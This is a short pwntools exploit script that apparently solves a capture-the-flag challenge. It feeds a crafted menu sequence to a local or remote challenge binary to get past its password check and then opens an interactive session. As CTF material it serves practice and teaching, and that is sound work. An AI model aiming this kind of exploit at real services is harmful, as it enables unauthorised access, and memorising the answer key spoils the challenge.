from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./challenge_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _add(num, _times):
    payload = b''
    _sendline(b'4) Change password (requires password)\n', b'1')
    for i in range(_times):
        payload += b'1\n'
        payload += num + b'\n'
    payload += b'3\n'
    _send(b'> ', payload)

def main():
    _add(b'584053', 3)
    _sendline(b'4) Change password (requires password)\n', b'2')
    _sendline(b'4) Change password (requires password)\n', b'3')
    _sendline(b'password\n> ', b'Total')
    check()

if __name__ == "__main__":
    main()
